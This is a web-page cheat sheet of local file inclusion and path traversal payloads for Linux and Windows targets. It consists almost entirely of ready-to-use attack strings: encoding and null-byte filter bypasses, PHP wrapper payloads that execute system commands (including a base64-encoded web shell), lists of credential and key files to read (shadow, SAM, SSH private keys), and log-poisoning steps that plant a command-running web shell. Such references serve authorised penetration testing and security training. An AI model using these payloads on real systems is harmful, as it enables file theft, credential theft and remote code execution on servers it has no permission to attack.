---
title: "LFI and Path Traversal Cheat Sheet: Payloads and PHP Wrappers"
description: >-
  Local file inclusion and path traversal payloads for Linux and Windows, including PHP wrappers, encoding tricks, file targets and log poisoning.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# LFI & Path Traversal

## LFI & Path Traversal — File Paths & PHP Wrappers

{% hint style="info" %}
**What is LFI & Path Traversal?**

Path traversal lets input escape an intended directory; local file inclusion lets an application include an unintended local file. A file-read endpoint may reveal bytes without executing them, while an include operation can evaluate supported content. Results depend on the filesystem, normalization steps, permissions, and the API opening the path.
{% endhint %}

<details open>

<summary>Basic Traversal</summary>

{% code title="Simple directory traversal" overflow="wrap" %}
```text
../../../etc/passwd
```
{% endcode %}

{% code title="Double-dot filter bypass" overflow="wrap" %}
```text
....//....//....//etc/passwd
```
{% endcode %}

{% code title="Double URL-encoded traversal" overflow="wrap" %}
```text
..%252f..%252f..%252fetc/passwd
```
{% endcode %}

{% code title="URL-encoded dots and slashes" overflow="wrap" %}
```text
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
```
{% endcode %}

{% code title="UTF-8 overlong encoding bypass" overflow="wrap" %}
```text
..%c0%af..%c0%af..%c0%afetc/passwd
```
{% endcode %}

{% code title="Backslash traversal" overflow="wrap" %}
```text
..\..\..\etc\passwd
```
{% endcode %}

{% code title="Absolute path (if no prepended path)" overflow="wrap" %}
```text
/etc/passwd
```
{% endcode %}

{% code title="Double-backslash bypass" overflow="wrap" %}
```text
....\\....\\....\\etc\\passwd
```
{% endcode %}

</details>

<details open>

<summary>Null Byte &amp; Truncation</summary>

{% code title="Null byte bypass (PHP &lt; 5.3.4)" overflow="wrap" %}
```text
../../../etc/passwd%00
```
{% endcode %}

{% code title="Null byte with extension" overflow="wrap" %}
```text
../../../etc/passwd%00.php
```
{% endcode %}

{% code title="Null byte with image extension" overflow="wrap" %}
```text
../../../etc/passwd%00.jpg
```
{% endcode %}

{% code title="PHP &lt; 5.3" overflow="wrap" %}
```text
../../../etc/passwdAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```
{% endcode %}

{% code title="Dot at end bypass" overflow="wrap" %}
```text
../../../etc/passwd/.
```
{% endcode %}

</details>

<details open>

<summary>PHP Wrappers</summary>

{% code title="Read source code as base64" overflow="wrap" %}
```text
php://filter/convert.base64-encode/resource=index.php
```
{% endcode %}

{% code title="ROT13 encoded source" overflow="wrap" %}
```text
php://filter/read=string.rot13/resource=index.php
```
{% endcode %}

{% code title="UTF-16 conversion" overflow="wrap" %}
```text
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
```
{% endcode %}

{% code title="Read from POST body (with POST data: &lt;?php system(&quot;id&quot;); ?&gt;)" overflow="wrap" %}
```text
php://input
```
{% endcode %}

{% code title="Data wrapper code execution" overflow="wrap" %}
```text
data://text/plain,<?php system("id"); ?>
```
{% endcode %}

{% code title="Base64 data wrapper code execution" overflow="wrap" %}
```text
data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOyA/Pg==
```
{% endcode %}

{% code title="Expect wrapper (if installed)" overflow="wrap" %}
```text
expect://id
```
{% endcode %}

{% code title="Zip wrapper (with uploaded zip)" overflow="wrap" %}
```text
zip://shell.jpg%23payload.php
```
{% endcode %}

{% code title="Phar wrapper deserialization" overflow="wrap" %}
```text
phar://uploads/shell.phar/test.php
```
{% endcode %}

{% code title="Chained filter + data wrapper" overflow="wrap" %}
```text
php://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8%2B
```
{% endcode %}

</details>

<details open>

<summary>Interesting Linux Files</summary>

{% code title="User accounts" overflow="wrap" %}
```text
/etc/passwd
```
{% endcode %}

{% code title="Password hashes (root only)" overflow="wrap" %}
```text
/etc/shadow
```
{% endcode %}

{% code title="Host mappings" overflow="wrap" %}
```text
/etc/hosts
```
{% endcode %}

{% code title="System hostname" overflow="wrap" %}
```text
/etc/hostname
```
{% endcode %}

{% code title="Environment variables" overflow="wrap" %}
```text
/proc/self/environ
```
{% endcode %}

{% code title="Current process command line" overflow="wrap" %}
```text
/proc/self/cmdline
```
{% endcode %}

{% code title="Standard input file descriptor" overflow="wrap" %}
```text
/proc/self/fd/0
```
{% endcode %}

{% code title="Debian/Ubuntu" overflow="wrap" %}
```text
/var/log/apache2/access.log
```
{% endcode %}

{% code title="RHEL/CentOS" overflow="wrap" %}
```text
/var/log/httpd/access_log
```
{% endcode %}

{% code title="Nginx access log" overflow="wrap" %}
```text
/var/log/nginx/access.log
```
{% endcode %}

{% code title="Authentication log" overflow="wrap" %}
```text
/var/log/auth.log
```
{% endcode %}

{% code title="SSH private key" overflow="wrap" %}
```text
/home/user/.ssh/id_rsa
```
{% endcode %}

{% code title="Bash command history" overflow="wrap" %}
```text
/home/user/.bash_history
```
{% endcode %}

{% code title="Root bash history" overflow="wrap" %}
```text
/root/.bash_history
```
{% endcode %}

{% code title="Kernel version" overflow="wrap" %}
```text
/proc/version
```
{% endcode %}

{% code title="Active TCP connections" overflow="wrap" %}
```text
/proc/net/tcp
```
{% endcode %}

</details>

<details open>

<summary>Interesting Windows Files</summary>

{% code title="Host mappings" overflow="wrap" %}
```text
C:\Windows\System32\drivers\etc\hosts
```
{% endcode %}

{% code title="Windows configuration" overflow="wrap" %}
```text
C:\Windows\win.ini
```
{% endcode %}

{% code title="SAM database (password hashes)" overflow="wrap" %}
```text
C:\Windows\System32\config\SAM
```
{% endcode %}

{% code title="IIS web config" overflow="wrap" %}
```text
C:\inetpub\wwwroot\web.config
```
{% endcode %}

{% code title="XAMPP Apache config" overflow="wrap" %}
```text
C:\xampp\apache\conf\httpd.conf
```
{% endcode %}

{% code title="Admin SSH private key" overflow="wrap" %}
```text
C:\Users\Administrator\.ssh\id_rsa
```
{% endcode %}

{% code title="Boot configuration (legacy)" overflow="wrap" %}
```text
C:\boot.ini
```
{% endcode %}

</details>

<details open>

<summary>Log Poisoning</summary>

{% code title="Poison access log via User-Agent header" overflow="wrap" %}
```text
User-Agent: <?php system($_GET['cmd']); ?>
```
{% endcode %}

{% code title="Inject into SSH auth log via username" overflow="wrap" %}
```php
<?php system($_GET['cmd']); ?>
```
{% endcode %}

{% code title="After poisoning" overflow="wrap" %}
```text
/var/log/apache2/access.log&cmd=id
```
{% endcode %}

{% code title="After poisoning" overflow="wrap" %}
```text
/var/log/mail.log
```
{% endcode %}

{% code title="After poisoning" overflow="wrap" %}
```text
/proc/self/environ
```
{% endcode %}

</details>
